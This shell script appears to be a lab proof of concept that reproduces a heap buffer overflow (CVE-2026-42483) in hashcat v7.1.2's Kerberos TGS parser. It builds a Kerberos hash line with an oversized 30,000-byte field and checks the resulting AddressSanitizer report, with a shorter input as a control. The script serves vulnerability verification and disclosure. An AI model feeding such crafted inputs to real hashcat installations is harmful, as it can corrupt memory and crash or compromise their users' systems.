#!/bin/sh
# Real v7.1.2 ASan hashcat CLI reproduction of CVE-2026-42483 with a
# lab-local CPU OpenCL backend (PoCL extracted under deps/pocl/).
# No network, no external target, loopback-only lab.
set -eu

cd "$(dirname "$0")/.."
mkdir -p work evidence

POCL="$PWD/deps/pocl"
CLI="src/hashcat-7.1.2/hashcat"

if [ ! -x "$CLI" ]; then
  echo "MISSING $CLI: build the pinned v7.1.2 tree with DEBUG=2 first"
  exit 2
fi
if [ ! -f "$POCL/etc/OpenCL/vendors/pocl.icd" ]; then
  echo "MISSING lab PoCL runtime under $POCL; see PROVENANCE.md"
  exit 2
fi

export LD_LIBRARY_PATH="$POCL/usr/lib/x86_64-linux-gnu${LD_LIBRARY_PATH:+:$LD_LIBRARY_PATH}"
export OCL_ICD_VENDORS="$POCL/etc/OpenCL/vendors"
export POCL_CACHE_DIR="$PWD/work/pocl-cache"
export POCL_DEVICES=cpu
export ASAN_OPTIONS=detect_leaks=0:abort_on_error=0
mkdir -p "$POCL_CACHE_DIR"

# The 3000-byte body stays inside the 22552-byte esalt allocation (intra-object
# write, invisible to ASan). A 30000-byte body crosses the allocation boundary.
python3 - <<'PY' > evidence/cli-inputs.txt
import hashlib
from pathlib import Path
checksum = "b548e10f5694ae018d7ad63c257af7dc"
edata2 = ("35e8e45658860bc31a859b41a08989265f4ef8afd75652ab4d7a30ef151bf6350d879ae189a8cb769e" * 2)[:64]
body = "".join("ABCD"[i % 4] for i in range(30000))
line = "$krb5tgs$23$*" + body + "*$" + checksum + "$" + edata2
Path("work/long.hash").write_text(line + "\n")
print("INPUT long body=30000 account_info_len=30003 line_len=%d sha256=%s" %
      (len(line), hashlib.sha256(line.encode()).hexdigest()))
PY

printf 'password\n' > work/pass.txt

count=0
run_case () {
  name=$1
  hashfile=$2
  set +e
  timeout 240 "$CLI" -m 13100 --backend-ignore-cuda --backend-ignore-hip \
    -w 1 -d 1 "$hashfile" work/pass.txt > "evidence/$name.out" 2>&1
  rc=$?
  set -e
  printf '%d' "$rc" > "evidence/$name.rc"
  printf '%s rc=%d\n' "$name" "$rc"
  count=$((count + 1))
}

expect_text () {
  grep -q "$2" "evidence/$1.out" || { echo "FAIL $1 missing: $2"; exit 1; }
}
expect_absent () {
  if grep -q "$2" "evidence/$1.out"; then echo "FAIL $1 unexpected: $2"; exit 1; fi
}

set +e
timeout 120 "$CLI" -I > evidence/cli-backend-info.out 2>&1
info_rc=$?
set -e
printf '%d' "$info_rc" > evidence/cli-backend-info.rc
printf 'cli-backend-info rc=%d\n' "$info_rc"
count=$((count + 1))

run_case cli-long-asan work/long.hash
run_case cli-safe-asan work/safe.hash
run_case cli-attack-asan work/attack.hash

# R3 at real-CLI scope: no field poisoning, real esalt allocation.
expect_text cli-backend-info 'The pocl project'
expect_text cli-long-asan 'AddressSanitizer: heap-buffer-overflow'
expect_text cli-long-asan 'WRITE of size 30003'
expect_text cli-long-asan 'module_13100.c:244'
expect_text cli-long-asan '22552-byte region'
# Controls: short and 3000-byte tokens parse without an ASan report.
expect_absent cli-safe-asan 'ERROR: AddressSanitizer'
expect_absent cli-attack-asan 'ERROR: AddressSanitizer'

printf 'CLI_POCL_OK %d/0\n' "$count"
